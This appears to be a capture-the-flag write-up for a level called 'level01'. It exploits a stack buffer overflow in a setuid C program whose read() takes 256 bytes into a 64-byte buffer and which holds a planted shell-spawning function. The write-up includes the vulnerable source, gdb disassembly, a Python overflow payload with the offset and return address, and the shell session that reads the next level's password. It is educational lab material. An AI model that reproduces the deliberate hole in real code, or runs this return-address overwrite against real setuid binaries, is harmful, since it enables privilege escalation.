Inside this level we have a file ono.c and the executable ono

```bash
$ ls -l
total 28
-rwsr-x--- 1 flag01  level01 16592 Jun  9  2026 ono
-r--r--r-- 1 level01 level01  1610 Jun  9  2026 ono.c
-r--r--r-- 1 level01 level01    57 Jun  9  2026 README
```

And when we look at the code inside the ono.c file we see that

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#define OPERATOR_LEN 64
#define MAX_RETRIES 3
#define DIAGNOSTIC_VERSION "2.1.4"

typedef struct {
    unsigned int flags;
    unsigned int retries;
    char version[16];
    char last_op[OPERATOR_LEN];
} diag_ctx_t;

static diag_ctx_t ctx;

static void __attribute__((noinline)) maintenance_exec(long code) {
    if (code == 0xdeadbeefL) {
        setreuid(geteuid(), geteuid());
        execl("/bin/sh", "sh", NULL);
    }
}

static void init_ctx(void) {
    memset(&ctx, 0, sizeof(ctx));
    ctx.flags = 0x1;
    ctx.retries = MAX_RETRIES;
    strncpy(ctx.version, DIAGNOSTIC_VERSION, sizeof(ctx.version) - 1);
}

static void print_header(void) {
    printf("\033[0;33m");
    printf("  [ONO-SENDAI VII] Cyberspace deck online.\n");
    printf("  [ONO-SENDAI VII] Diagnostic subsystem v%s\n", ctx.version);
    printf("  [ONO-SENDAI VII] Waiting for operator ID:\033[0m ");
    fflush(stdout);
}

static void run_diagnostic(void) {
    char op_id[OPERATOR_LEN];

    print_header();
    read(STDIN_FILENO, op_id, 256);

    strncpy(ctx.last_op, op_id, OPERATOR_LEN - 1);

    if (strncmp(op_id, "ONO_", 4) == 0) {
        printf("[ONO-SENDAI VII] Operator recognized. Running diagnostics...\n");
    } else {
        printf("[ONO-SENDAI VII] Unknown operator. Logging attempt.\n");
        ctx.retries--;
        if (ctx.retries == 0) {
            printf("[ONO-SENDAI VII] Max retries exceeded. Shutting down.\n");
            exit(1);
        }
    }
}

int main(void) {
    init_ctx();
    run_diagnostic();
    return 0;
}
```

The call to the read function is really dangerous because it reads at most 256 bytes but the buffer size is only 64, so we can overflow and make a ret2libcattack using the adress of execl function call, but before we need to find it, so let's go inside gdb

```bash
$ env -i gdb ./ono
(gdb) disas maintenance_exec
Dump of assembler code for function maintenance_exec:
   0x0000000000401276 <+0>:	endbr64
   0x000000000040127a <+4>:	push   %rbp
   0x000000000040127b <+5>:	mov    %rsp,%rbp
   0x000000000040127e <+8>:	push   %rbx
   0x000000000040127f <+9>:	sub    $0x18,%rsp
   0x0000000000401283 <+13>:	mov    %rdi,-0x18(%rbp)
   0x0000000000401287 <+17>:	mov    $0xdeadbeef,%eax
   0x000000000040128c <+22>:	cmp    %rax,-0x18(%rbp)
   0x0000000000401290 <+26>:	jne    0x4012ca <maintenance_exec+84>
   0x0000000000401292 <+28>:	call   0x401130 <geteuid@plt>
   0x0000000000401297 <+33>:	mov    %eax,%ebx
   0x0000000000401299 <+35>:	call   0x401130 <geteuid@plt>
   0x000000000040129e <+40>:	mov    %ebx,%esi
   0x00000000004012a0 <+42>:	mov    %eax,%edi
   0x00000000004012a2 <+44>:	call   0x401160 <setreuid@plt>
   0x00000000004012a7 <+49>:	mov    $0x0,%edx
   0x00000000004012ac <+54>:	lea    0xd55(%rip),%rax        # 0x402008
   0x00000000004012b3 <+61>:	mov    %rax,%rsi
   0x00000000004012b6 <+64>:	lea    0xd4e(%rip),%rax        # 0x40200b
   0x00000000004012bd <+71>:	mov    %rax,%rdi
   0x00000000004012c0 <+74>:	mov    $0x0,%eax
   0x00000000004012c5 <+79>:	call   0x401180 <execl@plt>
   0x00000000004012ca <+84>:	nop
   0x00000000004012cb <+85>:	mov    -0x8(%rbp),%rbx
   0x00000000004012cf <+89>:	leave
   0x00000000004012d0 <+90>:	ret
End of assembler dump.
```

So we decided to jump just after the jne instruction, so at the adress 0x0000000000401292. We just need to overflow 72 bytes to overflow return adress and put the new adress inside the payload. So we made a script in python

```python
import struct
import sys

from pwn import context

context.arch = "amd64"
context.os = "linux"

ADDR   = 0x0000000000401292
OFFSET = 72

payload = b"A" * OFFSET
payload += struct.pack("<Q", ADDR)

sys.stdout.buffer.write(payload)
```

and we execute it with cat so the pipe stay open and we get a beautiful bash to attack

```bash
$ (python3 script.py ; cat) | env -i ./ono
  [ONO-SENDAI VII] Cyberspace deck online.
  [ONO-SENDAI VII] Diagnostic subsystem v2.1.4
  [ONO-SENDAI VII] Waiting for operator ID: [ONO-SENDAI VII] Unknown operator. Logging attempt.
cat /home/flag01/.pass
3309s5bx9kagi0z0qt0erxvivievlh86
```
